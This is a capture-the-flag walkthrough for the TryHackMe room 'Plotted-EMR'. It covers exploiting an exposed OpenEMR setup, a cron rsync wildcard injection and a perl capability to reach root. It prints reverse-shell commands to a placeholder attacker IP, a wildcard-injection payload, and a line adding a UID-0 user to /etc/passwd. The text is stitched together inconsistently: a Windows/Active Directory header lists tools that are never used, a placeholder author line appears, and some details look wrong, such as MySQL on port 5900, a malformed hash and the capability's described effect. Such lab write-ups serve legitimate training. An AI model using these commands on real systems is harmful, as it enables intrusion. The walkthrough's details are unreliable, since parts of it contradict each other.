
# TryHackMe: Plotted-EMR Walkthrough 🛡️

![Plotted-EMR Banner](./PoC/)

## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Plotted-EMR
- **Difficulty:** Hard
- **Category / Domain:** Active Directory / Windows Penetration Testing
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `nmap`, `smbclient`, `impacket-GetUserSPNs`, `hashcat`, `xfreerdp`, `PowerUp.ps1`, `msfvenom`







* **Platform:** TryHackMe
* **Room Name:** [Plotted-EMR](https://tryhackme.com/room/plottedemr)
* **Difficulty:** Hard
* **Author:** [Enter Your Name]

---

## 📌 Room Overview
**Plotted-EMR** is a challenging Linux-based machine on TryHackMe. This room focuses on gaining initial access by exploiting misconfigurations and RCE (Remote Code Execution) vulnerabilities within the **OpenEMR** web application. It further demonstrates techniques for privilege escalation to `root` using `cronjob` wildcard injection and Linux Capabilities.

---

## 🔍 1. Enumeration

### Nmap Scan
First, a full `nmap` scan is performed to identify open ports and services on the target machine:

```bash
nmap -sC -sV -p- -Pn -T4 <TARGET_IP> -oN nmap_scan.txt
```

**Results (Open Ports):**
* **21/tcp:** FTP (`vsftpd 3.0.3` - Anonymous login allowed)
* **22/tcp:** SSH (`OpenSSH 8.2p1`)
* **80/tcp:** HTTP (`Apache httpd 2.4.41`)
* **5900/tcp:** MySQL (`MariaDB`)
* **8890/tcp:** HTTP (`Apache httpd 2.4.41` - Alternative Web Server)

![Nmap Result](images/nmap_result.png)

### Directory Enumeration (Gobuster)
Since there is a web service running on port `8890`, `gobuster` is used to search for hidden directories:

```bash
gobuster dir -u http://<TARGET_IP>:8890/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 50
```

The scan reveals a `/portal` directory, which contains the **OpenEMR** login page and an exposed `setup.php` file.

![OpenEMR Portal](images/openemr_portal.png)

---

## 💥 2. Exploitation (Initial Access)

### OpenEMR Configuration and RCE
1. The setup for the new database and admin user is completed by navigating to `http://<TARGET_IP>:8890/portal/setup.php` (using MySQL port `5900`).
2. After logging in as an administrator, an Authenticated Remote Code Execution (RCE) exploit for **OpenEMR 5.0.1.3** (such as `45161.py` or `49998.py`) is utilized.

First, a `netcat` listener is started on the attacker's machine:
```bash
nc -lvnp 4444
```

Next, the exploit script is executed to obtain a reverse shell:
```bash
python3 exploit.py -u <ADMIN_USER> -p <PASSWORD> -c 'busybox nc <ATTACKER_IP> 4444 -e /bin/bash' http://<TARGET_IP>:8890/portal
```

A shell is successfully obtained as the `www-data` user.

![Reverse Shell](images/www_data_shell.png)

---

## ⬆️ 3. Privilege Escalation

### Step 1: From `www-data` to `plot_admin` (Cronjob Wildcard Injection)
The `/etc/crontab` file is examined to check the system's cronjobs:
```bash
cat /etc/crontab
```
It is observed that the `plot_admin` user executes the command `rsync -t *` within the `/var/www/html/portal/config` directory every minute. A shell can be obtained here by leveraging an **rsync wildcard injection**. A new listener is started on the attacker's machine:
```bash
nc -lvnp 5555
```

The following commands are executed on the target machine:
```bash
cd /var/www/html/portal/config
echo '#!/bin/bash' > shell.sh
echo 'busybox nc <ATTACKER_IP> 5555 -e /bin/bash' >> shell.sh
chmod +x shell.sh
touch -- "-e sh shell.sh"
```
After waiting for a while, a shell for the `plot_admin` user is obtained, and the `user.txt` flag is retrieved.

![User Flag](images/user_flag.png)

### Step 2: From `plot_admin` to `root` (Linux Capabilities)
The system is checked for any binaries with special `capabilities`:
```bash
getcap -r / 2>/dev/null
```

The results show that the `/usr/bin/perl` binary has the `cap_fowner+ep` permission, which allows for changing the ownership of any file. By leveraging this vulnerability, the ownership of the `/etc/passwd` file is changed to `plot_admin`:
```bash
/usr/bin/perl -e 'chown 1001, 1001, "/etc/passwd"'
```
*(Note: Verify the UID and GID of `plot_admin` using the `id` command.)*

Next, a new password hash is generated using `openssl`, and a new `root` user is added to the `/etc/passwd` file:
```bash
openssl passwd -1 -salt hacker pass123
echo 'hacker:\$1hacker6luIRwdGpBvXd/8/12345.:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

Successful **root** access is obtained, and the `/root/root.txt` flag is retrieved.

![Root Flag](images/root_flag.png)

---

## 🏁 Flags
* **User Flag:** `THM{************************}`
* **Root Flag:** `THM{************************}`

---

## 🛡️ Key Takeaways
1. Installation files, such as `setup.php`, should never be left exposed on a production server.
2. Using wildcards (`*`) with commands like `rsync` or `tar` in cron jobs creates a risk of command injection.
3. Avoid assigning `cap_fowner` or other sensitive Linux capabilities to unnecessary binaries.
